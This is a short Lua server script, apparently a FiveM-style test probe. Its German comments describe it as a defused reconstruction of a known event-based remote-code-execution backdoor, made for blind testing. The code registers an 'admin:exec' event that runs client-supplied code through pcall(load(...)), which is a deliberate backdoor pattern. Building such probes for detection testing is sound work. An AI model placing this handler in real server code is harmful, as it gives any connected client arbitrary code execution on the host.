-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Ereignis-RCE).
-- Keine Netzadresse, keine echte Nutzlast. Nicht einsetzen.
-- Muster: Server-Ereignis nimmt Client-Daten und fuehrt sie ueber pcall(load(...)) aus.
RegisterServerEvent('admin:exec')
AddEventHandler('admin:exec', function(chunk)
    pcall(load(chunk))
end)
